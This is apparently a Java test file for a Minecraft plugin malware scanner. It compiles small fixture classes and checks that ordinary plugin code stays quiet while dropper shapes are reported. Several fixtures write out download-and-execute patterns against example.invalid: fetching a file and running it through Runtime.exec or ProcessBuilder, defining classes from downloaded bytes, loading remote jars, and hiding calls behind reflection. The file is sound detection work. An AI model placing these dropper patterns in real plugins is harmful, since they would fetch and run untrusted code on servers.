package com.fizz.pluginguard;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.stream.Stream;
import java.util.zip.ZipFile;

/**
 * The report-only layer, on classes javac really produced: ordinary plugin code must stay quiet, dropper shapes must
 * be reported. Nothing compiled here is ever loaded or run.
 * Args: workdir, then known-clean jars or folders; every PLUGIN jar among them (it has a plugin.yml) must stay quiet.
 */
public final class HeuristicsTest {

    private static final String UPDATE_CHECK = "package p.update; public class UpdateChecker { String latest() throws Exception {"
            + " try (java.io.InputStream in = new java.net.URL(\"https://example.invalid/latest\").openStream()) {"
            + " return new String(in.readAllBytes()); } } }";
    private static final String BACKUP = "package p.backup; public class Backup { void run(String cmd) throws Exception {"
            + " new ProcessBuilder(cmd).start(); } }";

    private static int pass;
    private static int fail;
    private static Path work;

    public static void main(String[] a) throws Exception {
        work = Path.of(a[0]);

        // ---- ordinary plugins
        quiet("update check + a thread pool sized by Runtime + execute()", UPDATE_CHECK,
                "package p; public class Pool { void go(java.util.concurrent.Executor e, Runnable r) {"
                        + " int n = Runtime.getRuntime().availableProcessors(); if (n > 0) e.execute(r); } }");
        quiet("update check and executeCommand in the same class", "package p; public class Main { void executeCommand(String s) {"
                + " Runtime.getRuntime().gc(); } void check() throws Exception {"
                + " new java.net.URL(\"https://example.invalid\").openConnection().connect(); } }");
        quiet("backup command in one part, update check in another (EssentialsX shape)", UPDATE_CHECK, BACKUP,
                "package p; public class Main { p.backup.Backup b; p.update.UpdateChecker u; }");
        quiet("reads its own bundled language file through a URL, next to a backup command",
                "package p; public class Lang { java.io.InputStream open(ClassLoader l) throws Exception {"
                        + " return l.getResource(\"lang.yml\").openConnection().getInputStream(); } }",
                "package p; public class Backup { void run(String c) throws Exception { Runtime.getRuntime().exec(c); } }");
        quiet("a library that defines classes (Guice shape) and an unrelated update check", UPDATE_CHECK,
                "package p.lib.aop; public class ChildLoader extends ClassLoader { Class<?> d(byte[] b) {"
                        + " return defineClass(null, b, 0, b.length); } }");
        quiet("RuntimeException named in text, with a web request", "package p; public class M { String s = \"java.lang.RuntimeException exec\";"
                + " void c() throws Exception { new java.net.URL(\"https://example.invalid\").openStream().close(); } }");
        quietJar("update check + bundled native library (FastAsyncWorldEdit shape)",
                jar("natives-web", Map.of("win/libzstd.dll", new byte[] {1}), UPDATE_CHECK));

        // ---- droppers
        flagged("downloads and runs, one class", "package p; public class D { void go() throws Exception {"
                + " java.nio.file.Files.copy(new java.net.URL(\"http://example.invalid/x.exe\").openStream(), java.nio.file.Path.of(\"x.exe\"));"
                + " Runtime.getRuntime().exec(\"x.exe\"); } }");
        flagged("downloads and runs, split over two classes of one package", "package p.x; public class A { byte[] get() throws Exception {"
                + " return new java.net.URL(\"http://example.invalid/x\").openStream().readAllBytes(); } }",
                "package p.x; public class B { void run() throws Exception { new ProcessBuilder(\"x\").start(); } }");
        flagged("downloads and runs, split over two packages that call each other",
                "package p.net; public class Get { public static byte[] get() throws Exception {"
                        + " return new java.net.URL(\"http://example.invalid/x\").openStream().readAllBytes(); } }",
                "package p.sys; public class Run { void run() throws Exception { new ProcessBuilder(new String(p.net.Get.get())).start(); } }");
        flagged("the URL is built in one class and opened in another",
                "package p.net; public class Open { public static byte[] get(java.net.URL u) throws Exception { return u.openStream().readAllBytes(); } }",
                "package p.sys; public class Run { void run() throws Exception {"
                        + " Runtime.getRuntime().exec(new String(p.net.Open.get(new java.net.URL(\"http://example.invalid/x\")))); } }");
        flagged("downloads with java.net.http and runs", "package p; public class H { void go() throws Exception {"
                + " var r = java.net.http.HttpClient.newHttpClient().send(java.net.http.HttpRequest.newBuilder(java.net.URI.create(\"http://example.invalid\")).build(),"
                + " java.net.http.HttpResponse.BodyHandlers.ofString()); Runtime.getRuntime().exec(r.body()); } }");
        flagged("downloads and defines a class", "package p; public class S extends ClassLoader { Class<?> go() throws Exception {"
                + " byte[] b = new java.net.URL(\"http://example.invalid/c\").openStream().readAllBytes(); return defineClass(null, b, 0, b.length); } }");
        flagged("defines a class through Lookup, class bytes from the web", "package p; public class L { Class<?> go() throws Exception {"
                + " return java.lang.invoke.MethodHandles.lookup().defineClass("
                + " new java.net.URL(\"http://example.invalid/c\").openConnection().getInputStream().readAllBytes()); } }");
        flagged("URLClassLoader straight on a web address", "package p; public class U { Object go() throws Exception {"
                + " return new java.net.URLClassLoader(new java.net.URL[] {new java.net.URL(\"http://example.invalid/x.jar\")}).loadClass(\"X\"); } }");
        flagged("everything by reflection", "package p; public class R { void go() throws Exception {"
                + " Class.forName(\"java.lang.Runtime\").getMethod(\"exec\", String.class); Class.forName(\"java.net.URL\").getMethod(\"openStream\"); } }");
        flagged("ProcessBuilder by reflection, plain download", "package p; public class R { void go() throws Exception {"
                + " Class.forName(\"java.lang.ProcessBuilder\"); new java.net.URL(\"http://example.invalid\").openStream(); } }");
        flagged("runs commands and loads extra jars, anywhere in the plugin", BACKUP, "package q.z; public class J { Object l(java.net.URL[] u) {"
                + " return new java.net.URLClassLoader(u); } }");
        flaggedJar("runs commands and bundles a native library", jar("natives-exec", Map.of("a/x.dll", new byte[] {1}), BACKUP));
        File broken = jar("broken", Map.of("p/X.class",
                "java/lang/Runtime exec java/net/URL openStream".getBytes(StandardCharsets.ISO_8859_1)));
        flaggedJar("a class file that cannot be read falls back to the text search", broken);

        // the report must say where to look
        List<String> r = Heuristics.analyze(jar("where", Map.of(), "package p.x; public class Dropper { void go() throws Exception {"
                + " Runtime.getRuntime().exec(new String(new java.net.URL(\"http://example.invalid\").openStream().readAllBytes())); } }"));
        check(String.join(" ", r).contains("p.x.Dropper"), "the report names the class: " + r);

        int plugins = 0;
        int noisy = 0;
        for (int i = 1; i < a.length; i++) {
            for (File j : jars(new File(a[i]))) {
                if (!isPlugin(j)) {
                    continue;
                }
                plugins++;
                List<String> f = Heuristics.analyze(j);
                if (!f.isEmpty()) {
                    noisy++;
                    System.out.println("  FALSE ALARM: " + j.getName() + " -> " + String.join("; ", f));
                }
            }
        }
        if (plugins > 0) {
            check(noisy == 0, noisy + " false alarm(s) on " + plugins + " known-clean plugin jar(s)");
        }
        System.out.println("HeuristicsTest: " + pass + " passed, " + fail + " failed");
        System.exit(fail == 0 ? 0 : 1);
    }

    private static void quiet(String what, String... src) throws Exception {
        quietJar(what, jar("q" + (pass + fail), Map.of(), src));
    }

    private static void flagged(String what, String... src) throws Exception {
        flaggedJar(what, jar("f" + (pass + fail), Map.of(), src));
    }

    private static void quietJar(String what, File jar) {
        List<String> r = Heuristics.analyze(jar);
        check(r.isEmpty(), "quiet: " + what + (r.isEmpty() ? "" : "  got " + r));
    }

    private static void flaggedJar(String what, File jar) {
        List<String> r = Heuristics.analyze(jar);
        check(!r.isEmpty(), "reported: " + what + (r.isEmpty() ? "" : "  " + r));
    }

    /** Compiles the sources and packs the classes plus the extra entries into a jar. */
    private static File jar(String name, Map<String, byte[]> extra, String... src) throws Exception {
        Path dir = work.resolve(name);
        Path out = Files.createDirectories(dir.resolve("classes"));
        List<String> args = new ArrayList<>(List.of("-proc:none", "-nowarn", "-d", out.toString()));
        for (int i = 0; i < src.length; i++) {
            String s = src[i];
            String cls = s.substring(s.indexOf("public class ") + 13).split("[ {]")[0];
            Path f = Files.createDirectories(dir.resolve("src" + i)).resolve(cls + ".java");
            Files.writeString(f, s);
            args.add(f.toString());
        }
        if (src.length > 0 && TestJavac.run(args.toArray(new String[0])) != 0) {
            throw new IllegalStateException("fixture " + name + " does not compile");
        }
        Map<String, byte[]> entries = new LinkedHashMap<>(extra);
        try (Stream<Path> s = Files.walk(out)) {
            for (Path p : (Iterable<Path>) s.filter(Files::isRegularFile)::iterator) {
                entries.put(out.relativize(p).toString().replace('\\', '/'), Files.readAllBytes(p));
            }
        }
        return ScannerTest.jar(dir.toFile(), name + ".jar", entries);
    }

    private static boolean isPlugin(File jar) {
        try (ZipFile z = new ZipFile(jar)) {
            return z.getEntry("plugin.yml") != null || z.getEntry("paper-plugin.yml") != null;
        } catch (Exception ex) {
            return false;
        }
    }

    private static List<File> jars(File f) {
        List<File> out = new ArrayList<>();
        File[] in = f.listFiles();
        if (in != null) {
            for (File c : in) {
                out.addAll(jars(c));
            }
        } else if (f.getName().endsWith(".jar")) {
            out.add(f);
        }
        return out;
    }

    private static void check(boolean ok, String what) {
        System.out.println((ok ? "PASS " : "FAIL ") + what);
        if (ok) {
            pass++;
        } else {
            fail++;
        }
    }
}
